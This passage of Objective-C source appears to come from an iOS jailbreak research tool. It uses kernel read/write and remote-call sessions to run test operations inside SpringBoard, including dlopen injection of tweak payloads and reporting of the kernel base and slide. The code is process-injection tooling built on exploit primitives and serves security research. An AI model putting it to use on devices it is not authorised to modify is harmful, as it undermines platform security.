                dlerrorOK ? 1 : 0, KRECyanideHex(errorPointer)];
            KRECyanideMinimalLogLine([NSString stringWithFormat:@"[M2] %@", dlerrorText]);
        }
    }
    record[@"dlerror"] = dlerrorText;
    record[@"classification"] = KRECyanideClassifyDlerror(dlerrorText);
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M2] dlopen FAILED variant=%@ path=%@ classification=%@ dlerror=%@",
        variant, path, record[@"classification"], dlerrorText]);
    (void)r_dlsym_call(R_TIMEOUT, "free", remoteString,
                       0, 0, 0, 0, 0, 0, 0);
}

static void KRECyanideRunInjectTweakOp(
    NSArray<NSDictionary<NSString *, id> *> *variantRecords,
    NSMutableArray<NSMutableDictionary<NSString *, id> *> *attempts,
    BOOL *okOut, NSString **detailOut,
    NSString **successVariantOut, NSString **successHandleOut) {
    BOOL anySuccess = NO;
    NSString *successVariant = @"";
    NSString *successHandle = @"";
    NSString *successPath = @"";
    for (NSDictionary<NSString *, id> *variantRecord in variantRecords) {
        NSString *variant = variantRecord[@"variant"];
        NSArray<NSDictionary<NSString *, NSString *> *> *paths =
            variantRecord[@"paths"];
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[M2] === variant %@: %lu placed path(s) ===",
            variant, (unsigned long)paths.count]);
        for (NSDictionary<NSString *, NSString *> *pathRecord in paths) {
            NSMutableDictionary<NSString *, id> *record =
                [NSMutableDictionary dictionary];
            KRECyanideAttemptDlopenPath(pathRecord[@"path"], variant,
                                        pathRecord[@"label"], record);
            [attempts addObject:record];
            if ([record[@"success"] boolValue]) {
                anySuccess = YES;
                successVariant = variant ?: @"";
                successHandle = record[@"handle"] ?: @"";
                successPath = record[@"path"] ?: @"";
                break;
            }
        }
        if (anySuccess) {
            KRECyanideMinimalLogLine([NSString stringWithFormat:
                @"[M2] variant %@ SUCCESS; skipping remaining variants",
                variant]);
            break;
        }
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[M2] variant %@ failed on all placed paths", variant]);
    }
    if (okOut) *okOut = anySuccess;
    if (successVariantOut) *successVariantOut = successVariant;
    if (successHandleOut) *successHandleOut = successHandle;
    if (detailOut) *detailOut = anySuccess ?
        [NSString stringWithFormat:
            @"dlopen SUCCESS variant=%@ handle=%@ path=%@ attempts=%lu",
            successVariant, successHandle, successPath,
            (unsigned long)attempts.count] :
        [NSString stringWithFormat:
            @"dlopen FAILED: all %lu attempt(s) across %lu variant(s); see [M2] dlerror lines",
            (unsigned long)attempts.count,
            (unsigned long)variantRecords.count];
}

// Holds the Duo session for 20 s with the live pump enabled (25 ms slices).
// This is the optional responsiveness test: if the pump works, SpringBoard's
// main run loop runs between slices and the device stays light; the session is
// still stopped immediately after the 20 s window.
static void KRECyanideRunHoldPumpOp(pid_t sessionPID, BOOL *okOut, NSString **detailOut) {
    const int holdSeconds = 20;
    BOOL heldAlive = YES;
    for (int sec = 1; sec <= holdSeconds; ++sec) {
        usleep(1000000);
        BOOL active = TerminusDuoGeneralSessionActive() &&
                      krw_duo_general_session_active();
        BOOL alive = KRECyanideProcessAlive(sessionPID);
        if ((sec % 5) == 0 || !active || !alive) {
            KRECyanideMinimalLogLine([NSString stringWithFormat:
                @"[M1] LIVE_PUMP_HOLD t=%d/%ds active=%d remote_call_duo=%d springboard_pid=%d alive=%d (pump=on slice_ms=25; session is held only for this window)",
                sec, holdSeconds, active ? 1 : 0,
                remote_call_duo_session_active() ? 1 : 0,
                (int)sessionPID, alive ? 1 : 0]);
        }
        if (!active || !alive) {
            heldAlive = NO;
            break;
        }
    }
    BOOL activeAtEnd = TerminusDuoGeneralSessionActive() &&
                       krw_duo_general_session_active();
    BOOL ok = heldAlive && activeAtEnd;
    if (okOut) *okOut = ok;
    if (detailOut) *detailOut = [NSString stringWithFormat:
        @"held=%ds live_pump=on slice_ms=25 session_active_at_end=%d springboard_alive=%d (then pumped off and stopped)",
        holdSeconds, activeAtEnd ? 1 : 0, heldAlive ? 1 : 0];
}

#pragma mark - Post-stop watchdog checks (+30 s / +60 s)

// Schedules two read-only checks after the session has been stopped. They only
// probe the SpringBoard pid with kill(pid, 0) and read the Duo lifecycle
// globals, proving whether the target survived after the session was released.
static void KRECyanideSchedulePostStopCheck(pid_t springboardPID, NSString *stepName) {
    if (springboardPID <= 1) return;
    NSString *label = [stepName copy];
    for (int i = 0; i < 2; ++i) {
        const int delaySeconds = (i == 0) ? 30 : 60;
        dispatch_after(dispatch_time(DISPATCH_TIME_NOW,
                                     (int64_t)delaySeconds * NSEC_PER_SEC),
                       dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
            BOOL alive = KRECyanideProcessAlive(springboardPID);
            KRECyanideMinimalLogLine([NSString stringWithFormat:
                @"[M1] POST_STOP_CHECK +%ds step=%@ springboard_pid=%d alive=%d duo_active=%d remote_call_duo=%d local_state=%d used_up=%d (session is not held; alive=1 means no respring detected)",
                delaySeconds, label, (int)springboardPID, alive ? 1 : 0,
                TerminusDuoGeneralSessionActive() ? 1 : 0,
                remote_call_duo_session_active() ? 1 : 0,
                remote_call_has_local_state() ? 1 : 0,
                TerminusDuoSessionUsedUp() ? 1 : 0]);
        });
    }
}

#pragma mark - One-shot test driver

static NSDictionary<NSString *, id> *
KRECyanideRunOneShotWithContext(KRECyanideOneShotStep step,
                                NSArray<NSDictionary<NSString *, id> *> *injectVariants,
                                unsigned int hostedContextId,
                                BOOL hostedKeepSession) {
    NSString *stepName = KRECyanideStepName(step);
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M1] === ONE-SHOT begin: step=%@ keep_session=%d (Init -> live pump ON -> op -> pump OFF -> immediate Stop unless keep_session=1) ===",
        stepName, hostedKeepSession ? 1 : 0]);

    BOOL usedDuo = NO;
    NSString *path = @"none";
    NSString *errorText = @"";
    BOOL opRan = NO;
    BOOL opOK = NO;
    NSString *opDetail = @"skipped (init failed)";
    pid_t sessionPID = 0;
    NSMutableArray<NSMutableDictionary<NSString *, id> *> *injectAttempts = nil;
    BOOL injectSuccess = NO;
    NSString *injectVariant = @"";
    NSString *injectHandle = @"";
    KRECyanideHostedOpInfo hostedInfo;
    memset(&hostedInfo, 0, sizeof(hostedInfo));

    uint64_t initStartNs = KRECyanideNowNs();
    BOOL initOK = KRECyanideStartRemoteSession(&usedDuo, &path, &errorText);
    uint64_t initEndNs = KRECyanideNowNs();
    double initMs = (double)(initEndNs - initStartNs) / 1e6;

    if (initOK) {
        sessionPID = usedDuo ? krw_duo_general_session_pid() : remote_call_current_pid();
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[M1] init PASS step=%@ path=%@ session_pid=%d init_ms=%.1f; running op now (no hold wait)",
            stepName, path, (int)sessionPID, initMs]);

        uint64_t opStartNs = KRECyanideNowNs();
        switch (step) {
            case KRECyanideOneShotStepInitStop:
                // No remote operation at all: start -> stop immediately.
                opRan = NO;
                opOK = YES;
                opDetail = @"no remote call (init only)";
                break;
            case KRECyanideOneShotStepGetpid:
                opRan = YES;
                KRECyanideRunGetpidOp(&opOK, &opDetail);
                break;
            case KRECyanideOneShotStepMemory:
                opRan = YES;
                KRECyanideRunMemoryOp(&opOK, &opDetail);
                break;
            case KRECyanideOneShotStepAppWindows:
                opRan = YES;
                KRECyanideRunAppWindowsOp(&opOK, &opDetail);
                break;
            case KRECyanideOneShotStepViewSetTag:
                opRan = YES;
                KRECyanideRunViewSetTagOp(&opOK, &opDetail);
                break;
            case KRECyanideOneShotStepProcessInfo:
                opRan = YES;
                KRECyanideRunProcessInfoOp(&opOK, &opDetail);
                break;
            case KRECyanideOneShotStepHoldPump:
                opRan = YES;
                KRECyanideRunHoldPumpOp(sessionPID, &opOK, &opDetail);
                break;
            case KRECyanideOneShotStepBatch2c2f:
                opRan = YES;
                KRECyanideRunBatch2c2fOp(&opOK, &opDetail);
                break;
            case KRECyanideOneShotStepInjectTweak:
                opRan = YES;
                injectAttempts = [NSMutableArray array];
                KRECyanideRunInjectTweakOp(injectVariants, injectAttempts,
                                           &opOK, &opDetail,
                                           &injectVariant, &injectHandle);
                injectSuccess = opOK;
                break;
            case KRECyanideOneShotStepHostedWindow:
                opRan = YES;
                KRECyanideRunHostedRegisterOp(hostedContextId, &hostedInfo,
                                              &opOK, &opDetail);
                break;
        }
        uint64_t opEndNs = KRECyanideNowNs();
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[M1] op result: step=%@ ran=%d ok=%d ms=%.1f detail=%@",
            stepName, opRan ? 1 : 0, opOK ? 1 : 0,
            (double)(opEndNs - opStartNs) / 1e6, opDetail ?: @""]);
    } else {
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[M1] init FAILED step=%@ path=%@ ms=%.1f error=%@ (no operation was run)",
            stepName, path, initMs, errorText.length ? errorText : @"unknown"]);
    }

    // Stop immediately after the single operation (or after a failed start on
    // the Duo path, where stop is a safe no-op when nothing was opened).
    uint64_t stopStartNs = KRECyanideNowNs();
    double holdMs = initOK ? (double)(stopStartNs - initEndNs) / 1e6 : 0.0;
    int stopRC = 0;
    BOOL stopOK = YES;
    BOOL sessionHeld = NO;
    if (initOK) {
        BOOL keepHostedSession = (step == KRECyanideOneShotStepHostedWindow) &&
                                 hostedKeepSession && opOK;
        if (keepHostedSession) {
            sessionHeld = YES;
            holdMs = (double)(KRECyanideNowNs() - initEndNs) / 1e6;
            KRECyanideMinimalLogLine([NSString stringWithFormat:
                @"[hosted] KEEP SESSION: step=%@ keep_session=1 op_ok=1 -> pump stays ON slice_ms=25 and Duo session stays ACTIVE (not stopped yet); press Stop Hosted Window to unregister + pump OFF + TerminusDuoGeneralSessionStop. elapsed_ms=%.1f",
                stepName, holdMs]);
            KRECyanideLogSessionState(@"kept session state (hosted keep mode)");
        } else {
            KRECyanideMinimalLogLine([NSString stringWithFormat:
                @"[M1] STOP requested step=%@ hold_ms=%.1f (init return -> stop call; NOT held after this)",
                stepName, holdMs]);
            if (usedDuo) {
                stopOK = KRECyanideStopDuoSession(&stopRC);
            } else {
                stopOK = KRECyanideStopTaskRopSession(&stopRC);
            }
            KRECyanideLogSessionState(@"post-stop session state");
        }
    } else if (usedDuo) {
        // A failed Duo start may have partially attached; stop/cleanup is safe.
        KRECyanideMinimalLogLine(@"[M1] init failed on Duo path; calling TerminusDuoGeneralSessionStop() defensively");
        stopOK = KRECyanideStopDuoSession(&stopRC);
    }
    uint64_t stopEndNs = KRECyanideNowNs();
    double stopMs = sessionHeld ? 0.0 : (double)(stopEndNs - stopStartNs) / 1e6;

    BOOL springboardAlive = KRECyanideProcessAlive(sessionPID);
    if (initOK && !sessionHeld) {
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[M1] STOPPED step=%@ stop_ok=%d stop_ms=%.1f hold_released=1 hold_ms=%.1f springboard_pid=%d alive_after_stop=%d usedUp=%d requiresReboot=%d",
            stepName, stopOK ? 1 : 0, stopMs, holdMs,
            (int)sessionPID, springboardAlive ? 1 : 0,
            TerminusDuoSessionUsedUp() ? 1 : 0,
            TerminusDuoCleanupRequiresReboot() ? 1 : 0]);
    } else if (initOK && sessionHeld) {
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[hosted] SESSION HELD step=%@ springboard_pid=%d alive=%d usedUp=0(pending stop) requiresReboot=%d active=%d",
            stepName, (int)sessionPID, springboardAlive ? 1 : 0,
            TerminusDuoCleanupRequiresReboot() ? 1 : 0,
            TerminusDuoGeneralSessionActive() ? 1 : 0]);
    }

    // Same-process re-init probe: Cyanide's Duo worker accepts one connection
    // per app process. After a session is consumed, usedUp=1 and the next
    // same-process start must refuse locally (no worker start, target untouched).
    BOOL reinitAttempted = NO;
    BOOL reinitStarted = NO;
    NSString *reinitError = @"";
    if (initOK && usedDuo && !sessionHeld && TerminusDuoSessionUsedUp()) {
        reinitAttempted = YES;
        NSString *reErr = nil;
        reinitStarted = TerminusDuoGeneralSessionStartWithLogger(
            ^(NSString *line) { (void)line; }, &reErr);
        reinitError = reErr ?: @"";
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[M1] same-process REINIT probe (expected refusal by design): attempted=1 started=%d error=%@ usedUp=%d requiresReboot=%d",
            reinitStarted ? 1 : 0,
            reinitError.length ? reinitError : @"none",
            TerminusDuoSessionUsedUp() ? 1 : 0,
            TerminusDuoCleanupRequiresReboot() ? 1 : 0]);
        if (reinitStarted) {
            KRECyanideMinimalLogLine(@"[M1] WARNING: unexpected same-process re-init success; stopping it immediately");
            TerminusDuoGeneralSessionStop();
            stopOK = NO;
        }
    }

    if (initOK && usedDuo && !sessionHeld && sessionPID > 1) {
        KRECyanideSchedulePostStopCheck(sessionPID, stepName);
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[M1] POST_STOP_CHECK scheduled +30s/+60s for springboard_pid=%d (step=%@)",
            (int)sessionPID, stepName]);
    }

    BOOL ok = initOK && opOK && stopOK;
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M1] === ONE-SHOT RESULT: step=%@ init_ok=%d op_ran=%d op_ok=%d stop_ok=%d hold_ms=%.1f ok=%d used_up=%d requires_reboot=%d error=%@ ===",
        stepName, initOK ? 1 : 0, opRan ? 1 : 0, opOK ? 1 : 0,
        stopOK ? 1 : 0, holdMs, ok ? 1 : 0,
        TerminusDuoSessionUsedUp() ? 1 : 0,
        TerminusDuoCleanupRequiresReboot() ? 1 : 0,
        (initOK && opOK && stopOK) ? @"none" : (errorText.length ? errorText : (opOK ? @"stop/cleanup" : @"op failed"))]);

    NSMutableDictionary<NSString *, id> *result = [@{
        @"ok": @(ok),
        @"init_ok": @(initOK),
        @"path": path ?: @"none",
        @"step": stepName,
        @"live_pump": @((initOK && usedDuo) ? YES : NO),
        @"op_ran": @(opRan),
        @"op_ok": @(opOK),
        @"op_detail": opDetail ?: @"",
        @"stop_ok": @(stopOK),
        @"stop_rc": @(stopRC),
        @"hold_ms": @(holdMs),
        @"init_ms": @(initMs),
        @"stop_ms": @(stopMs),
        @"session_pid": @(sessionPID),
        @"springboard_alive_after_stop": @(springboardAlive),
        @"used_up": @(TerminusDuoSessionUsedUp() ? YES : NO),
        @"requires_reboot": @(TerminusDuoCleanupRequiresReboot() ? YES : NO),
        @"reopen_suffices": @(TerminusDuoCleanupReopenSuffices() ? YES : NO),
        @"reinit_attempted": @(reinitAttempted),
        @"reinit_started": @(reinitStarted),
        @"reinit_error": reinitError ?: @"",
        @"error": errorText ?: @"",
        @"kernel_ready": @(kernel_session_ready() ? YES : NO),
        @"session_held": @(sessionHeld),
    } mutableCopy];
    if (injectAttempts) {
        result[@"inject_success"] = @(injectSuccess);
        result[@"inject_variant"] = injectVariant ?: @"";
        result[@"inject_handle"] = injectHandle ?: @"";
        result[@"inject_attempts"] = [injectAttempts copy];
    }
    if (step == KRECyanideOneShotStepHostedWindow) {
        result[@"hosted_context_id"] = @(hostedContextId);
        result[@"hosted_cls_found"] = @(hostedInfo.clsFound ? YES : NO);
        result[@"hosted_ctrl"] = @(hostedInfo.ctrl);
        result[@"hosted_ctrl_cls"] = @(hostedInfo.ctrlCls);
        result[@"hosted_register_ok"] = @(opOK ? YES : NO);
        result[@"hosted_invoke_ok"] = @(hostedInfo.invokeOK ? YES : NO);
        result[@"hosted_invoke_main_ok"] = @(hostedInfo.invokeMainOK ? YES : NO);
        result[@"hosted_invoke_main_sent"] = @(hostedInfo.invokeMainSent ? YES : NO);
        result[@"hosted_invoke_offmain_ok"] = @(hostedInfo.invokeFallbackOK ? YES : NO);
        result[@"hosted_invoke_mode"] = hostedInfo.invokeOK ?
            (hostedInfo.invokeMainOK ? @"main" : @"off-main-fallback") : @"failed";
        result[@"hosted_sig_from_fallback"] = @(hostedInfo.sigFromFallback ? YES : NO);
        result[@"hosted_nargs"] = @(hostedInfo.numberOfArguments);
        result[@"hosted_retlen"] = @(hostedInfo.methodReturnLength);
        result[@"hosted_unregister_supported"] = @(hostedInfo.unregisterSupported ? YES : NO);
    }
    return [result copy];
}

static NSDictionary<NSString *, id> *KRECyanideRunOneShot(KRECyanideOneShotStep step) {
    return KRECyanideRunOneShotWithContext(step, nil, 0, NO);
}

NSDictionary<NSString *, id> *KRECyanideMinimalOneShotInitStop(void) {
    return KRECyanideRunOneShot(KRECyanideOneShotStepInitStop);
}
NSDictionary<NSString *, id> *KRECyanideMinimalOneShotGetpid(void) {
    return KRECyanideRunOneShot(KRECyanideOneShotStepGetpid);
}
NSDictionary<NSString *, id> *KRECyanideMinimalOneShotMemory(void) {
    return KRECyanideRunOneShot(KRECyanideOneShotStepMemory);
}
NSDictionary<NSString *, id> *KRECyanideMinimalOneShotAppWindows(void) {
    return KRECyanideRunOneShot(KRECyanideOneShotStepAppWindows);
}
NSDictionary<NSString *, id> *KRECyanideMinimalOneShotViewSetTag(void) {
    return KRECyanideRunOneShot(KRECyanideOneShotStepViewSetTag);
}
NSDictionary<NSString *, id> *KRECyanideMinimalOneShotProcessInfo(void) {
    return KRECyanideRunOneShot(KRECyanideOneShotStepProcessInfo);
}
NSDictionary<NSString *, id> *KRECyanideMinimalOneShotHoldPump(void) {
    return KRECyanideRunOneShot(KRECyanideOneShotStepHoldPump);
}
NSDictionary<NSString *, id> *KRECyanideMinimalOneShotBatch2c2f(void) {
    return KRECyanideRunOneShot(KRECyanideOneShotStepBatch2c2f);
}

NSDictionary<NSString *, id> *KRECyanideMinimalInjectTweakAllVariants(void) {
    KRECyanideMinimalLogLine(@"[M2] === Inject Tweak all variants begin (placement -> Duo session -> dlopen 4 variants -> immediate stop) ===");
    NSString *prepError = nil;
    NSArray<NSDictionary<NSString *, id> *> *variantRecords =
        KRECyanidePrepareInjectPayloads(&prepError);
    if (variantRecords.count == 0) {
        NSString *message = prepError ?: @"no payload could be placed";
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[M2] Inject Tweak aborted before opening a Duo session: %@",
            message]);
        return @{
            @"ok": @NO,
            @"init_ok": @NO,
            @"path": @"none",
            @"step": @"inject-tweak-all-variants",
            @"live_pump": @NO,
            @"op_ran": @NO,
            @"op_ok": @NO,
            @"op_detail": message,
            @"stop_ok": @YES,
            @"stop_rc": @0,
            @"hold_ms": @0.0,
            @"init_ms": @0.0,
            @"stop_ms": @0.0,
            @"session_pid": @0,
            @"springboard_alive_after_stop": @NO,
            @"used_up": @(TerminusDuoSessionUsedUp() ? YES : NO),
            @"requires_reboot": @(TerminusDuoCleanupRequiresReboot() ? YES : NO),
            @"reopen_suffices": @(TerminusDuoCleanupReopenSuffices() ? YES : NO),
            @"reinit_attempted": @NO,
            @"reinit_started": @NO,
            @"reinit_error": @"",
            @"error": message,
            @"kernel_ready": @(kernel_session_ready() ? YES : NO),
            @"inject_success": @NO,
            @"inject_variant": @"",
            @"inject_handle": @"",
            @"inject_attempts": @[],
        };
    }
    return KRECyanideRunOneShotWithContext(KRECyanideOneShotStepInjectTweak,
                                           variantRecords, 0, NO);
}

NSDictionary<NSString *, id> *KRECyanideMinimalHostedWindowRegister(unsigned int contextId, BOOL keepSessionAlive) {
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[hosted] === Hosted Window Test begin: context_id=0x%08x level=10000010.0 keep_session=%d (local window already created in this app) ===",
        contextId, keepSessionAlive ? 1 : 0]);
    if (contextId == 0) {
        NSString *message = @"context_id is 0 (local UIWindow/_contextId creation failed); no Duo session was opened";
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[hosted] refused: %@", message]);
        return @{
            @"ok": @NO,
            @"init_ok": @NO,
            @"path": @"none",
            @"step": @"hosted-window-register",
            @"live_pump": @NO,
            @"op_ran": @NO,
            @"op_ok": @NO,
            @"op_detail": message,
            @"stop_ok": @YES,
            @"stop_rc": @0,
            @"hold_ms": @0.0,
            @"init_ms": @0.0,
            @"stop_ms": @0.0,
            @"session_pid": @0,
            @"springboard_alive_after_stop": @NO,
            @"used_up": @(TerminusDuoSessionUsedUp() ? YES : NO),
            @"requires_reboot": @(TerminusDuoCleanupRequiresReboot() ? YES : NO),
            @"reopen_suffices": @(TerminusDuoCleanupReopenSuffices() ? YES : NO),
            @"reinit_attempted": @NO,
            @"reinit_started": @NO,
            @"reinit_error": @"",
            @"error": message,
            @"kernel_ready": @(kernel_session_ready() ? YES : NO),
            @"session_held": @NO,
            @"hosted_context_id": @(contextId),
            @"hosted_cls_found": @NO,
            @"hosted_ctrl": @0,
            @"hosted_ctrl_cls": @0,
            @"hosted_register_ok": @NO,
            @"hosted_invoke_ok": @NO,
            @"hosted_invoke_main_ok": @NO,
            @"hosted_invoke_main_sent": @NO,
            @"hosted_invoke_offmain_ok": @NO,
            @"hosted_invoke_mode": @"not-run",
            @"hosted_sig_from_fallback": @NO,
            @"hosted_nargs": @0,
            @"hosted_retlen": @0,
            @"hosted_unregister_supported": @NO,
        };
    }
    NSDictionary<NSString *, id> *result =
        KRECyanideRunOneShotWithContext(KRECyanideOneShotStepHostedWindow,
                                        nil, contextId, keepSessionAlive);
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[hosted] === Hosted Window Test end: ok=%d init_ok=%d register_ok=%d session_held=%d stop_ok=%d invoke_mode=%@ alive=%d error=%@ ===",
        [result[@"ok"] boolValue] ? 1 : 0,
        [result[@"init_ok"] boolValue] ? 1 : 0,
        [result[@"hosted_register_ok"] boolValue] ? 1 : 0,
        [result[@"session_held"] boolValue] ? 1 : 0,
        [result[@"stop_ok"] boolValue] ? 1 : 0,
        result[@"hosted_invoke_mode"] ?: @"?",
        [result[@"springboard_alive_after_stop"] boolValue] ? 1 : 0,
        result[@"error"] ?: @""]);
    return result;
}

NSDictionary<NSString *, id> *KRECyanideMinimalHostedWindowStopSession(void) {
    KRECyanideMinimalLogLine(@"[hosted] === Stop Hosted Window session begin (keep-session cleanup) ===");
    BOOL active = TerminusDuoGeneralSessionActive() ||
                  krw_duo_general_session_active() ||
                  remote_call_duo_session_active() ||
                  remote_call_has_local_state();
    if (!active) {
        KRECyanideMinimalLogLine(@"[hosted] stop session: no active Duo session (already stopped); nothing to stop");
        return @{
            @"ok": @YES,
            @"session_was_active": @NO,
            @"stop_ok": @YES,
            @"stop_rc": @0,
            @"stop_ms": @0.0,
            @"unregister_attempted": @NO,
            @"unregister_ok": @NO,
            @"reinit_attempted": @NO,
            @"reinit_started": @NO,
            @"reinit_error": @"",
            @"springboard_pid": @0,
            @"springboard_alive_after_stop": @NO,
            @"used_up": @(TerminusDuoSessionUsedUp() ? YES : NO),
            @"requires_reboot": @(TerminusDuoCleanupRequiresReboot() ? YES : NO),
            @"reopen_suffices": @(TerminusDuoCleanupReopenSuffices() ? YES : NO),
            @"error": @"",
        };
    }

    pid_t sessionPID = krw_duo_general_session_pid();
    if (sessionPID <= 1) sessionPID = remote_call_current_pid();
    int currentRemotePID = remote_call_current_pid();
    BOOL unregisterAttempted = NO;
    BOOL unregisterOK = NO;
    if (gKRWHostedCtrl && r_is_objc_ptr(gKRWHostedCtrl) &&
        gKRWHostedContextId != 0) {
        if (gKRWHostedCtrlPID > 1 && currentRemotePID == gKRWHostedCtrlPID) {
            unregisterAttempted = YES;
            BOOL responds = r_responds(gKRWHostedCtrl,
                                       "unregisterWindowWithContextID:") ? YES : NO;
            if (responds) {
                (void)r_msg2(gKRWHostedCtrl, "unregisterWindowWithContextID:",
                             (uint64_t)gKRWHostedContextId, 0, 0, 0);
                unregisterOK = r_last_call_ok() ? YES : NO;
                KRECyanideMinimalLogLine([NSString stringWithFormat:
                    @"[hosted] stop session: unregisterWindowWithContextID(0x%08x) ctrl=0x%llx call_ok=%d",
                    gKRWHostedContextId, (unsigned long long)gKRWHostedCtrl,
                    unregisterOK ? 1 : 0]);
            } else {
                KRECyanideMinimalLogLine([NSString stringWithFormat:
                    @"[hosted] stop session: ctrl=0x%llx does not respond to unregisterWindowWithContextID:",
                    (unsigned long long)gKRWHostedCtrl]);
            }
        } else {
            KRECyanideMinimalLogLine([NSString stringWithFormat:
                @"[hosted] stop session: skip unregister (stored ctrl pid=%d != current remote pid=%d)",
                gKRWHostedCtrlPID, currentRemotePID]);
        }
    } else {
        KRECyanideMinimalLogLine(@"[hosted] stop session: no stored SpringBoard controller/context (nothing to unregister)");
    }

    uint64_t stopStartNs = KRECyanideNowNs();
    int stopRC = 0;
    BOOL stopOK = KRECyanideStopDuoSession(&stopRC);
    double stopMs = (double)(KRECyanideNowNs() - stopStartNs) / 1e6;
    KRECyanideLogSessionState(@"post-stop session state (hosted keep stop)");
    BOOL springboardAlive = KRECyanideProcessAlive(sessionPID);
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[hosted] stop session done: unregister_attempted=%d unregister_ok=%d stop_ok=%d stop_rc=%d stop_ms=%.1f springboard_pid=%d alive_after_stop=%d usedUp=%d requiresReboot=%d",
        unregisterAttempted ? 1 : 0, unregisterOK ? 1 : 0,
        stopOK ? 1 : 0, stopRC, stopMs, (int)sessionPID,
        springboardAlive ? 1 : 0,
        TerminusDuoSessionUsedUp() ? 1 : 0,
        TerminusDuoCleanupRequiresReboot() ? 1 : 0]);

    BOOL reinitAttempted = NO;
    BOOL reinitStarted = NO;
    NSString *reinitError = @"";
    if (TerminusDuoSessionUsedUp()) {
        reinitAttempted = YES;
        NSString *reErr = nil;
        reinitStarted = TerminusDuoGeneralSessionStartWithLogger(
            ^(NSString *line) { (void)line; }, &reErr);
        reinitError = reErr ?: @"";
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[hosted] stop session same-process REINIT probe (expected refusal by design): attempted=1 started=%d error=%@ usedUp=%d requiresReboot=%d",
            reinitStarted ? 1 : 0,
            reinitError.length ? reinitError : @"none",
            TerminusDuoSessionUsedUp() ? 1 : 0,
            TerminusDuoCleanupRequiresReboot() ? 1 : 0]);
        if (reinitStarted) {
            KRECyanideMinimalLogLine(@"[hosted] WARNING: unexpected same-process re-init success; stopping it immediately");
            TerminusDuoGeneralSessionStop();
            stopOK = NO;
        }
    }
    if (sessionPID > 1) {
        KRECyanideSchedulePostStopCheck(sessionPID, @"hosted-window-keep-stop");
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[hosted] POST_STOP_CHECK scheduled +30s/+60s for springboard_pid=%d (step=hosted-window-keep-stop)",
            (int)sessionPID]);
    }

    gKRWHostedCtrl = 0;
    gKRWHostedContextId = 0;
    gKRWHostedCtrlPID = 0;
    BOOL ok = stopOK;
    return @{
        @"ok": @(ok),
        @"session_was_active": @YES,
        @"stop_ok": @(stopOK),
        @"stop_rc": @(stopRC),
        @"stop_ms": @(stopMs),
        @"unregister_attempted": @(unregisterAttempted),
        @"unregister_ok": @(unregisterOK),
        @"reinit_attempted": @(reinitAttempted),
        @"reinit_started": @(reinitStarted),
        @"reinit_error": reinitError ?: @"",
        @"springboard_pid": @(sessionPID),
        @"springboard_alive_after_stop": @(springboardAlive),
        @"used_up": @(TerminusDuoSessionUsedUp() ? YES : NO),
        @"requires_reboot": @(TerminusDuoCleanupRequiresReboot() ? YES : NO),
        @"reopen_suffices": @(TerminusDuoCleanupReopenSuffices() ? YES : NO),
        @"error": stopOK ? @"" : @"TerminusDuoGeneralSessionStop did not fully release the session",
    };
}

NSDictionary<NSString *, id> *KRECyanideMinimalStatus(void) {
    BOOL ready = kernel_session_ready() ? YES : NO;
    BOOL active = terminus_backend_is_active() ? YES : NO;
    uint64_t base = 0, slide = 0;
    if (ready) {
        KRWInfo info = krw_info();
        base = info.kernelBase;
        slide = info.kernelSlide;
    }
    return @{
        @"kernel_ready": @(ready),
        @"backend_active": @(active),
        @"ksafe_available": @(ksafe_available() ? YES : NO),
        @"kernel_base": KRECyanideHex(base),
        @"kernel_slide": KRECyanideHex(slide),
        @"profile": @(terminus_backend_profile_name() ?: "?"),
        @"remote_local_state": @(remote_call_has_local_state() ? YES : NO),
        @"remote_target_pid": @(remote_call_current_pid()),
        @"duo_session_active": @(TerminusDuoGeneralSessionActive() ? YES : NO),
        @"duo_session_used_up": @(TerminusDuoSessionUsedUp() ? YES : NO),
        @"cleanup_requires_reboot": @(TerminusDuoCleanupRequiresReboot() ? YES : NO),
        @"gKernelUsesMTE": @(gKernelUsesMTE ? YES : NO),
        @"device_has_mte": @(device_has_mte() ? YES : NO),
        @"log_path": KRECyanideMinimalLogPath(),
    };
}
